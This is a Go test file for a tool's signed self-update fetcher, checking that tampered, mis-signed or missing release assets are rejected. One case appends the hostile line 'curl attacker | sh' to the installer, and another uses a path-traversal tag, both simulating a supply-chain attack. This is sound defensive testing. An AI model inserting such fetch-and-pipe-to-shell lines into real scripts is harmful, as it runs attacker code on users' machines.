package update

import (
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/hex"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"tmatrix/internal/update/releasesig"
)

const fixtureInstaller = "#!/bin/sh\necho fixture installer\n"

type releaseFixture struct {
	tag, installer, checksums, signature string
	missing                              string // asset name answered with 404
}

func signedFixture(t *testing.T, key ed25519.PrivateKey) releaseFixture {
	t.Helper()
	sum := sha256.Sum256([]byte(fixtureInstaller))
	checksums := strings.Repeat("a", 64) + "  tmatrix_1.2.3_linux_amd64.tar.gz\n" + hex.EncodeToString(sum[:]) + "  install.sh\n"
	return releaseFixture{
		tag: "v1.2.3", installer: fixtureInstaller, checksums: checksums,
		signature: string(releasesig.Encode(ed25519.Sign(key, []byte(checksums)))),
	}
}

// serve answers the GitHub latest-release API and per-tag asset downloads,
// recording every requested path.
func serve(t *testing.T, fixture releaseFixture, public ed25519.PublicKey) (releaseSource, *[]string) {
	t.Helper()
	var mu sync.Mutex
	var paths []string
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		paths = append(paths, r.URL.Path)
		mu.Unlock()
		assets := map[string]string{
			"/repos/latest": `{"tag_name":"` + fixture.tag + `","assets":[]}`,
			"/download/" + fixture.tag + "/install.sh":        fixture.installer,
			"/download/" + fixture.tag + "/checksums.txt":     fixture.checksums,
			"/download/" + fixture.tag + "/checksums.txt.sig": fixture.signature,
		}
		body, ok := assets[r.URL.Path]
		if !ok || (fixture.missing != "" && strings.HasSuffix(r.URL.Path, "/"+fixture.missing)) {
			http.NotFound(w, r)
			return
		}
		w.Write([]byte(body))
	}))
	t.Cleanup(server.Close)
	return releaseSource{
		client: server.Client(), latestURL: server.URL + "/repos/latest",
		downloadBase: server.URL + "/download", publicKey: public,
	}, &paths
}

func testKey(t *testing.T) (ed25519.PublicKey, ed25519.PrivateKey) {
	t.Helper()
	public, private, err := ed25519.GenerateKey(nil)
	if err != nil {
		t.Fatal(err)
	}
	return public, private
}

func TestFetchVerifiesSignedReleaseFromOneTag(t *testing.T) {
	public, private := testKey(t)
	fixture := signedFixture(t, private)
	source, paths := serve(t, fixture, public)
	release, err := source.fetch()
	if err != nil {
		t.Fatal(err)
	}
	if release.tag != "v1.2.3" || string(release.installer) != fixtureInstaller ||
		string(release.checksums) != fixture.checksums || string(release.signature) != fixture.signature {
		t.Fatalf("unexpected release %+v", release)
	}
	want := "/repos/latest,/download/v1.2.3/install.sh,/download/v1.2.3/checksums.txt,/download/v1.2.3/checksums.txt.sig"
	if got := strings.Join(*paths, ","); got != want {
		t.Fatalf("requests = %s", got)
	}
}

func TestFetchFailsClosed(t *testing.T) {
	public, private := testKey(t)
	_, otherKey := testKey(t)
	for _, tc := range []struct {
		name   string
		change func(*releaseFixture)
		want   string
	}{
		{"tampered installer", func(f *releaseFixture) { f.installer += "curl attacker | sh\n" }, "install.sh does not match its signed checksum"},
		{"tampered checksums", func(f *releaseFixture) { f.checksums = strings.Replace(f.checksums, "aaaa", "bbbb", 1) }, "signature does not match"},
		{"signature from another key", func(f *releaseFixture) {
			f.signature = string(releasesig.Encode(ed25519.Sign(otherKey, []byte(f.checksums))))
		}, "signature does not match"},
		{"malformed signature", func(f *releaseFixture) { f.signature = "not base64!\n" }, "signature is malformed"},
		{"missing signature", func(f *releaseFixture) { f.missing = "checksums.txt.sig" }, "release signature: HTTP 404"},
		{"missing checksums", func(f *releaseFixture) { f.missing = "checksums.txt" }, "release checksums: HTTP 404"},
		{"installer not in checksums", func(f *releaseFixture) {
			f.checksums = strings.Repeat("a", 64) + "  tmatrix_1.2.3_linux_amd64.tar.gz\n"
			f.signature = string(releasesig.Encode(ed25519.Sign(private, []byte(f.checksums))))
		}, "no single entry for install.sh"},
		{"invalid tag", func(f *releaseFixture) { f.tag = "v1.2.3/../../x" }, "no valid version tag"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			fixture := signedFixture(t, private)
			tc.change(&fixture)
			source, _ := serve(t, fixture, public)
			release, err := source.fetch()
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("err = %v, want %q", err, tc.want)
			}
			if release.installer != nil {
				t.Fatal("failed verification returned installer content")
			}
		})
	}
}

func TestOfficialSourceUsesEmbeddedKeyAndPinnedRepository(t *testing.T) {
	source := officialSource()
	if !source.publicKey.Equal(releasesig.Official()) || len(source.publicKey) != ed25519.PublicKeySize {
		t.Fatal("official source does not use the embedded release key")
	}
	if source.latestURL != "https://api.github.com/repos/xmarkclx/tmatrix/releases/latest" ||
		source.downloadBase != "https://github.com/xmarkclx/tmatrix/releases/download" {
		t.Fatalf("unexpected release URLs %s %s", source.latestURL, source.downloadBase)
	}
}
